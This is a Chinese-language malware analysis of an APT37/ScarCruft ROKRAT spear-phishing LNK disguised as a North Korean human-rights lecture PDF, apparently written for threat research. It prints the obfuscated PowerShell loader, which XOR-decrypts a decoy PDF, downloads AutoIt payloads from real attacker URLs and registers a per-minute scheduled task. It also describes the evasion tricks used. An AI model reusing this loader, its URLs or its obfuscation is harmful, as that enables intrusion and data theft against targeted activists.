# [sample] 朝鲜 APT37（ScarCruft）ROKRAT 2025-12 涉朝人权讲题诱饵 LNK（伪造 PDF 悬停属性提示 + PowerShell 块注释混淆实样）

* **攻击类型**：APT 定向鱼叉攻击（LNK 悬停属性伪造诱骗与自切片释放掩护 PDF + AutoIt 载荷投递）
* **活跃时间与地区**：2025-12-02 首次捕获 · 朝鲜关联组织面向脱北者团体、人权学者与涉朝智库定向投递（原文未披露具体发案数或感染量）
* **涉事软件与样本**：伪装诱饵文件 `2025 북한인권 청년 아카데미 강의 주제.pdf.lnk`（`38,929` 字节 = `0x9811`，图标指向 `.pdf`）；威胁组织 `APT37`（`ScarCruft` / `ROKRAT`）；投递与执行组件 `%windir%\system32\cmd.exe`、`C:\Windows\SysWow64\WindowsPowerShell\v1.0\powershell.exe`；落地文件 `C:\Users\Public\Videos\AutoIt3.exe`、`C:\Users\Public\Videos\LYwMHfE.pdf`；计划任务 `LYwMHfE`；载荷分发 URL `https://jlrandsons.co.uk/wp-admin/maint/plugin/decrease/?naQ=yxXhl0`、`https://jlrandsons.co.uk/wp-admin/maint/plugin/decrease/?HEC=BeQva1`（情报关联合法云盘 C2：Dropbox / pCloud / Yandex）；SHA-256 `4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04`；本地样本总库 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT37_(ScarCruft_ROKRAT)_4f2617a971b9_4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT37_(ScarCruft_ROKRAT)_4f2617a971b9c78c.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：涉朝人权讲题鱼叉投递

* **行为序列与强迫交互**：
  1. 攻击者以“2025 朝鲜人权青年学院讲课主题”为主题制作韩文鱼叉诱饵文件 `2025 북한인권 청년 아카데미 강의 주제.pdf.lnk`，向脱北者团体、人权学者、记者与涉朝智库人员定向发送。
  2. 快捷方式将 `IconLocation` 设为 `.pdf`，在默认隐藏已知扩展名的 Windows 资源管理器中呈现为普通 PDF 文档。
* **真实诱骗原话 / 界面文案**：

> **【伪装诱饵文件名】**
> * `"2025 북한인권 청년 아카데미 강의 주제.pdf.lnk"`（“2025 朝鲜人权青年学院讲课主题.pdf”）

#### 阶段 2：伪造悬停属性提示（Tooltip）欺骗安全核查

* **行为序列与强迫交互**：
  1. 针对具备基础安全核查习惯的学者与记者，攻击者在 LNK 的 `Description` 描述字段中刻意写入三行仿真属性文本。
  2. 当受害者将鼠标悬停在文件图标上查验文件类型与大小时，Windows 资源管理器悬停提示框会显示伪造的 PDF 文档大小（`355 KB`）与修改日期，诱导受害者放松警惕并双击运行。
* **真实诱骗原话 / 界面文案**：

> **【LNK 伪造悬停属性提示文案（`Description` 字段）】**
> * `"Type: PDF Document\r\nSize: 355 KB\r\nDate modified: 03/23/2025 10:23"`（“类型：PDF 文档 / 大小：355 KB / 修改日期：03/23/2025 10:23”）

#### 阶段 3：PowerShell 自切片解密掩护 PDF 并自删除 LNK

* **行为序列与强迫交互**：
  1. 受害者双击后，LNK 以 `ShowCommand = 7`（最小化不激活）拉起 `%windir%\system32\cmd.exe` 并调用 `C:\Windows\SysWow64\WindowsPowerShell\v1.0\powershell.exe` 执行内嵌命令。
  2. PowerShell 首先在当前目录检索长度为 `0x00009811`（`38,929` 字节）的 `.lnk` 文件；若用户直接在压缩包预览中双击导致当前工作目录未命中，则自动回退递归搜索 `%USERPROFILE%\appdata\local\temp` 目录。
  3. 定位自身后，通过 `[System.IO.BinaryReader]` 从偏移 `0x00001844` 处读取 `0x000056D8`（`22,232` 字节）数据并逐字节与 `0x73` 异或解密，去掉 `.lnk` 后缀写出真实掩护 PDF（实测解密头部为 `%PDF-1.4`），随即打开该 PDF 供受害者阅读，并调用 `remove-item -force` 销毁原始 `.lnk` 文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：远端拉取 AutoIt 载荷并注册分钟级持久化任务

* **行为序列与强迫交互**：
  1. 脚本切换工作目录至 `C:\Users\Public\Videos\`，通过 `Invoke-WebRequest` 从被控站点 `jlrandsons.co.uk` 先后下载 `AutoIt3.exe` 与编译脚本载荷 `LYwMHfE.pdf`。
  2. 随后注册名为 `LYwMHfE` 的交互式计划任务（描述随机串 `gLdcPTtKNusFMVvzJnOX`），以 1 分钟为间隔、持续 365 天定时执行 `AutoIt3.exe C:\Users\Public\Videos\LYwMHfE.pdf`，进而加载 `ROKRAT` 后门并借助 Dropbox、pCloud、Yandex 等合法云盘通道通信窃密。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **LNK 元数据与 UTF-16LE 命令行实样取证**：样本全长 `38,929` 字节，静态解析其 Unicode `StringData` 与 `EnvironmentVariableDataBlock` 提取完整属性及载荷如下：
  * **`Description`**：`Type: PDF Document\r\nSize: 355 KB\r\nDate modified: 03/23/2025 10:23`
  * **`IconLocation`**：`.pdf`
  * **`Arguments`（精简保留核心结构与混淆片段）**：

```powershell
/c C:\Windows\SysWow64\WindowsPowerShell\v1.0\powershell.exe -Command "$jrinexj5=0;<#Add-AppProvisionedPackage#>$nc1gmttm='le'+'ng'+'th';<#Add-AppProvisionedPackage#>$enu1eunl=Get-Location;$uynm6uhk=&(gcm *et-Child*) *.lnk;<#Add-AppProvisionedPackage#>$uynm6uhk=$uynm6uhk|where-object{$_.$nc1gmttm -eq 0x00009811};<#Add-AppProvisionedPackage#>if([string]::IsNullOrEmpty($uynm6uhk)){$jrinexj5=1;$enu1eunl=$env:USERPROFILE+'\appdata\local\temp';$uynm6uhk=Get-ChildItem -Path $enu1eunl -Recurse -Filter *.lnk|where-object{$_.$nc1gmttm -eq 0x00009811}|ForEach-Object{$_.FullName}|Select-Object -First 1};$pvz06rl0=$uynm6uhk[0..($uynm6uhk.$nc1gmttm-5)] -join '';$g6tlysf0=[System.IO.BinaryReader]::new([System.IO.File]::open($uynm6uhk,[System.IO.FileMode]::Open,[System.IO.FileAccess]::Read,[System.IO.FileShare]::Read));try{$g6tlysf0.BaseStream.Seek(0x00001844,[System.IO.SeekOrigin]::Begin);$krbd7oph=$g6tlysf0.ReadBytes(0x000056D8);}finally{$g6tlysf0.Close()};...$rwsqzirc=0x73+$byRem;$krbd7oph[$b25yyojg]=$krbd7oph[$b25yyojg] -bxor $rwsqzirc;...[System.IO.File]::WriteAllBytes($pvz06rl0,$krbd7oph);& $h7mbrilb;remove-item -path $zk6feqr1 -force;$yhfwjjea='C:\Users\Public\Videos\';Set-Location -Path $yhfwjjea;Invoke-WebRequest -Uri 'https://jlrandsons.co.uk/wp-admin/maint/plugin/decrease/?naQ=yxXhl0' -OutFile 'AutoIt3.exe';Invoke-WebRequest -Uri 'https://jlrandsons.co.uk/wp-admin/maint/plugin/decrease/?HEC=BeQva1' -OutFile 'LYwMHfE.pdf';...$j7f2j9qm=&(gcm new-sche*TaskAc*) -Execute $c3yprfor -Argument $x0a3rcs7;Register-ScheduledTask -Action $j7f2j9qm -Trigger $ob3ojdm6 -Principal $fmx9bdg5 -TaskName 'LYwMHfE' -Description 'gLdcPTtKNusFMVvzJnOX'"
```

* **静态对抗技术特征**：
  * **良性 Cmdlet 块注释噪声**：在语句间高频插入 `<#Add-AppProvisionedPackage#>` 等良性系统管理 Cmdlet 注释，稀释恶意关键词密度。
  * **字符串拆分与通配符 Cmdlet 调用**：将属性名拆分为 `'le'+'ng'+'th'`，使用 `&(gcm *et-Child*)` 替代 `Get-ChildItem`、使用 `&(gcm new-sche*TaskAc*)` 替代 `New-ScheduledTaskAction`，规避直接命令行匹配。
  * **双路径自定位与掩护文档销毁替换**：兼容直接解压双击与压缩包临时目录双击（`%USERPROFILE%\appdata\local\temp`），在写出 `%PDF-1.4` 掩护文档并弹出后立即删除原始 `.lnk` 抹除痕迹。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于 MalwareBazaar 捕获实样与本地静态取证整理）
* **真实下载样本**：
  * MalwareBazaar：`https://bazaar.abuse.ch/sample/4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04/`
  * 完整 SHA-256：`4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT37_(ScarCruft_ROKRAT)_4f2617a971b9_4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT37_(ScarCruft_ROKRAT)_4f2617a971b9c78c.lnk`
  * 语料库离线归档路径：[4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/4f2617a971b9c78c/4f2617a971b9c78c8b215d6cb65525ff56f0633a3bcd381695a19efe08156a04.lnk)
